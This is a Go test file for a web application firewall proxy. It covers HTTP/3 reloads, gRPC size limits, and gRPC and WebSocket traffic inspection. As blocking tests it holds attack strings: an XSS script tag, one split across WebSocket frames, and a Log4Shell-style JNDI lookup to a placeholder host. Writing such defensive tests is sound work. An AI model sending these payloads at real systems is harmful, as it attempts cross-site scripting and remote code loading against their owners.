package proxy

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"crypto/tls"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/quic-go/quic-go/http3"
	"mogate/internal/model"
)

func TestHTTP3Lifecycle(t *testing.T) {
	m, _ := setup(t)
	m.bindHost = "127.0.0.1"
	origin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		fmt.Fprint(w, r.Header.Get("X-Forwarded-Proto"))
	}))
	defer origin.Close()
	site := siteFor(t, origin.URL)
	pair, roots := makeCachedPair(t, "app.local", time.Now().Add(time.Hour))
	site.CertPEM, site.KeyPEM, site.TLSEnabled = string(pair), string(pair), true
	addr := fmt.Sprintf("127.0.0.1:%d", site.ListenPort)
	config := &tls.Config{RootCAs: roots, ServerName: "app.local"}
	tr := &http.Transport{TLSClientConfig: config.Clone()}
	defer tr.CloseIdleConnections()
	client := &http.Client{Transport: tr, Timeout: 5 * time.Second}
	check := func(client *http.Client, major int, alt string) {
		t.Helper()
		resp, body := request(t, client, site, "app.local", "/", "")
		if resp.ProtoMajor != major || resp.Header.Get("Alt-Svc") != alt || body != "https" {
			t.Fatal(resp.Proto, resp.Header, body)
		}
	}
	bind := func() net.PacketConn {
		t.Helper()
		c, err := net.ListenPacket("udp", addr)
		if err != nil {
			t.Fatal(err)
		}
		return c
	}
	load(t, m, site)
	check(client, 1, "")
	busy := bind()
	site.HTTP3Enabled = true
	if m.Reload([]model.Site{site}) == nil {
		t.Fatal("ignored UDP conflict")
	}
	check(client, 1, "")
	busy.Close()
	if err := m.ReloadConfig([]model.Site{site}, *m.settings.Load(), m.dataDir, func() error { return errors.New("fail commit") }); err == nil {
		t.Fatal("ignored commit failure")
	}
	bind().Close()
	load(t, m, site)
	alt := fmt.Sprintf(`h3=":%d"; ma=86400`, site.ListenPort)
	check(client, 1, alt)
	h3 := &http3.Transport{TLSClientConfig: config.Clone()}
	defer h3.Close()
	h3client := &http.Client{Transport: h3, Timeout: 5 * time.Second}
	check(h3client, 3, alt)
	other := site
	other.HTTP3Enabled = false
	other.Domains = []string{"other.local"}
	other.ID = "other"
	load(t, m, site, other)
	if resp, _ := request(t, h3client, site, "other.local", "/", ""); resp.StatusCode != 421 {
		t.Fatal(resp.StatusCode)
	}
	site.HTTP3Enabled = false
	load(t, m, site)
	check(client, 1, "")
	bind().Close()
	site.HTTP3Enabled = true
	load(t, m, site)
	load(t, m)
	bind().Close()
}

func grpcFrame(s string) []byte {
	return append(binary.BigEndian.AppendUint32([]byte{0}, uint32(len(s))), s...)
}

func TestGRPCSizeDiagnostics(t *testing.T) {
	var m Manager
	var compressed bytes.Buffer
	z := gzip.NewWriter(&compressed)
	if _, err := z.Write(make([]byte, grpcLimit+10)); err != nil {
		t.Fatal(err)
	}
	if err := z.Close(); err != nil {
		t.Fatal(err)
	}
	frame := grpcFrame(compressed.String())
	frame[0] = 1
	wire := grpcFrame(strings.Repeat("a", grpcLimit))
	for _, tc := range []struct {
		raw     []byte
		chunked bool
		want    string
	}{
		{wire, false, "请求体总量超限 · Content-Length 声明 1048581 字节"},
		{wire, true, "请求体总量超限 · 已读取至少 1048577 字节"},
		{append(grpcFrame("abc"), frame...), false, "解码后消息累计超限 · 已读取至少 1048577 字节"},
	} {
		r := httptest.NewRequest("POST", "/", bytes.NewReader(tc.raw))
		r.Header.Set("Content-Type", "application/grpc")
		r.Header.Set("Grpc-Encoding", "gzip")
		if tc.chunked {
			r.ContentLength = -1
		}
		v := m.inspectGRPC(model.Site{}, r, "")
		if v.StatusCode != 413 || !strings.Contains(v.RuleMsg, tc.want) || !strings.Contains(v.RuleMsg, "上限 1 MiB") {
			t.Fatal(v)
		}
	}
}

func TestGRPCInspection(t *testing.T) {
	m, sink := setup(t)
	origin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { io.Copy(w, r.Body) }))
	defer origin.Close()
	site := siteFor(t, origin.URL)
	site.WSGRPCInspect = true
	site.Engines.Coraza = true
	if err := m.pipeline.Reload(model.Policy{Coraza: model.CorazaConfig{Enabled: true, ParanoiaLevel: 1, AnomalyThreshold: 5}}); err != nil {
		t.Fatal(err)
	}
	load(t, m, site)
	check := func(raw []byte, want int) {
		t.Helper()
		req, err := http.NewRequest("POST", fmt.Sprintf("http://127.0.0.1:%d/pkg.Call/Method", site.ListenPort), bytes.NewReader(raw))
		if err != nil {
			t.Fatal(err)
		}
		req.Host = "app.local"
		req.Header.Set("Content-Type", "application/grpc+proto")
		resp, err := origin.Client().Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		got, _ := io.ReadAll(resp.Body)
		if resp.StatusCode != want || want == 200 && !bytes.Equal(got, raw) {
			t.Fatalf("got %d headers %v want %d", resp.StatusCode, resp.Header, want)
		}
	}
	good := grpcFrame("\n\x06你好")
	attack := append(grpcFrame("normal"), grpcFrame("\n\x19<script>alert(1)</script>")...)
	check(good, 200)
	check(attack, 403)
	if e := <-sink.events; e.Engine != "wsgrpc" || e.AttackType != "GRPCAttack" {
		t.Fatal(e)
	}
	check(grpcFrame("abc")[:6], 400)
	check(grpcFrame(strings.Repeat("a", grpcLimit)), 413)
	site.WSGRPCInspect = false
	site.Engines.Coraza = false
	load(t, m, site)
	check(attack, 200)
}

func maskedFrame(op byte, msg string) []byte {
	frame := []byte{op, 128 | byte(len(msg)), 1, 2, 3, 4}
	for i := range len(msg) {
		frame = append(frame, msg[i]^byte(i%4+1))
	}
	return frame
}

func TestWebSocketInspection(t *testing.T) {
	m, sink := setup(t)
	received := make(chan []byte, 1)
	up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Sec-WebSocket-Extensions") != "" {
			t.Error("negotiated compression")
		}
		c, rw, err := http.NewResponseController(w).Hijack()
		if err != nil {
			t.Error(err)
			return
		}
		defer c.Close()
		c.SetDeadline(time.Now().Add(5 * time.Second))
		io.WriteString(c, "HTTP/1.1 101 Switching Protocols\r\nConnection: Upgrade\r\nUpgrade: websocket\r\n\r\n")
		data, _ := io.ReadAll(rw.Reader)
		received <- data
	}))
	defer up.Close()
	site := siteFor(t, up.URL)
	site.WSGRPCInspect = true
	load(t, m, site)
	c, err := net.DialTimeout("tcp", fmt.Sprintf("127.0.0.1:%d", site.ListenPort), time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	c.SetDeadline(time.Now().Add(6 * time.Second))
	good := maskedFrame(129, "hello")
	prefix := maskedFrame(1, "<scr")
	ping := maskedFrame(137, "ping")
	want := bytes.Join([][]byte{good, ping}, nil)
	initial := bytes.Join([][]byte{good, prefix, ping}, nil)
	wire := append([]byte("GET /socket HTTP/1.1\r\nHost: app.local\r\nConnection: Upgrade\r\nUpgrade: websocket\r\nSec-WebSocket-Extensions: permessage-deflate\r\n\r\n"), initial...)
	wire = append(wire, maskedFrame(128, "ipt>alert(1)</script>")...)
	if _, err = c.Write(wire); err != nil {
		t.Fatal(err)
	}
	br := bufio.NewReader(c)
	resp, err := http.ReadResponse(br, nil)
	if err != nil || resp.StatusCode != 101 {
		t.Fatal(resp, err)
	}
	var closeFrame [4]byte
	if _, err = io.ReadFull(br, closeFrame[:]); err != nil || closeFrame != [4]byte{136, 2, 3, 240} {
		t.Fatal(closeFrame, err)
	}
	select {
	case got := <-received:
		if !bytes.Equal(got, want) {
			t.Fatalf("forwarded %x", got)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("origin never closed")
	}
	select {
	case e := <-sink.events:
		if e.Engine != "wsgrpc" || e.AttackType != "WSAttack" || e.Action != "blocked" {
			t.Fatal(e)
		}
	default:
		t.Fatal("missing WS event")
	}
}

func TestGRPCH2C(t *testing.T) {
	m, _ := setup(t)
	protocols := &http.Protocols{}
	protocols.SetUnencryptedHTTP2(true)
	up := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.ProtoMajor != 2 {
			t.Error("lost HTTP/2")
		}
		w.Header().Set("Content-Type", "application/grpc")
		w.Header().Set("Trailer", "Grpc-Status")
		io.Copy(w, r.Body)
		w.Header().Set("Grpc-Status", "0")
	}))
	up.Config.Protocols = protocols
	up.Start()
	defer up.Close()
	site := siteFor(t, up.URL)
	site.WSGRPCInspect = true
	load(t, m, site)
	tr := &http.Transport{Protocols: protocols}
	defer tr.CloseIdleConnections()
	client := &http.Client{Transport: tr, Timeout: 5 * time.Second}
	payload := grpcFrame("hello")
	resp, err := client.Post(fmt.Sprintf("http://127.0.0.1:%d/demo/Call", site.ListenPort), "application/grpc", bytes.NewReader(payload))
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	got, err := io.ReadAll(resp.Body)
	if err != nil || !bytes.Equal(got, payload) || resp.Trailer.Get("Grpc-Status") != "0" {
		t.Fatal(got, err, resp.Header, resp.Trailer)
	}
}

func TestWebSocketHandshake(t *testing.T) {
	m, sink := setup(t)
	up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { w.WriteHeader(204) }))
	defer up.Close()
	site := siteFor(t, up.URL)
	site.WSGRPCInspect = true
	load(t, m, site)
	for _, c := range []struct{ path, header string }{{"/socket?q=%3Cscript%3E", ""}, {"/socket", "${jndi:ldap://example.invalid}"}} {
		r := httptest.NewRequest("GET", c.path, nil)
		r.Header.Set("Upgrade", "websocket")
		r.Header.Set("X-Client", c.header)
		rec := httptest.NewRecorder()
		m.serve(endpoint{port: site.ListenPort}, rec, r)
		if rec.Code != 403 {
			t.Fatal(rec.Code)
		}
		if e := <-sink.events; e.Engine != "wsgrpc" || e.AttackType != "WSAttack" {
			t.Fatal(e)
		}
	}
}
